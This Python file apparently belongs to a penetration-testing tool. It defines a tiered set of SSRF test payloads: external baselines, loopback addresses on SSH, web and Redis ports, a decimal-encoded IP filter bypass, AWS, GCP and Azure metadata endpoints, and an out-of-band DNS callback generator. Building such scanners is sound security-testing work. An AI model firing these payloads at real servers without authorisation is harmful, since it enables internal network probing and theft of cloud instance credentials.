from typing import List, Dict
from dataclasses import dataclass
import time

@dataclass
class Payload:
    value: str
    category: str  # SAFE, INTERNAL, METADATA
    description: str

class PayloadMutator:
    def __init__(self):
        self.payloads = []

    def get_payloads(self, use_internal: bool = False, use_metadata: bool = False) -> List[Payload]:
        payloads = []

        # 1. SAFE Payloads (For Differential Analysis)
        # These help establish if the server is fetching external URLs at all
        payloads.append(Payload("http://example.com", "SAFE", "External Baseline (RFC 2606)"))
        payloads.append(Payload("http://non-existent-domain.test", "SAFE", "NXDOMAIN Baseline"))
        payloads.append(Payload("https://www.google.com", "SAFE", "High-Availability External"))

        # 2. INTERNAL Payloads (Tier 2 - PT)
        if use_internal:
            payloads.append(Payload("http://127.0.0.1", "INTERNAL", "Loopback IPv4"))
            payloads.append(Payload("http://localhost", "INTERNAL", "Loopback Hostname"))
            payloads.append(Payload("http://[::1]", "INTERNAL", "Loopback IPv6"))
            payloads.append(Payload("http://0.0.0.0", "INTERNAL", "Any Address"))
            payloads.append(Payload("http://2130706433", "INTERNAL", "Decimal IP (127.0.0.1)"))
            # Common ports
            ports = [22, 80, 443, 8080, 6379] # SSH, HTTP, HTTPS, Web, Redis
            for port in ports:
                 payloads.append(Payload(f"http://127.0.0.1:{port}", "INTERNAL", f"Loopback Port {port}"))

        # 3. METADATA Payloads (Tier 3 - PT Verified)
        if use_metadata:
             payloads.append(Payload("http://169.254.169.254/latest/meta-data/", "METADATA", "AWS Metadata"))
             payloads.append(Payload("http://metadata.google.internal/", "METADATA", "GCP Metadata"))
             payloads.append(Payload("http://169.254.169.254/metadata/instance?api-version=2021-02-01", "METADATA", "Azure Metadata"))

        return payloads

    def generate_oob_payload(self, domain: str) -> Payload:
        """Generates a unique OOB payload if domain is provided"""
        # In a real implementation, this would generate a unique ID and register it
        # For now, we simulate the structure
        unique_id = int(time.time())
        return Payload(f"http://{unique_id}.{domain}", "SAFE", "OOB DNS Verification")
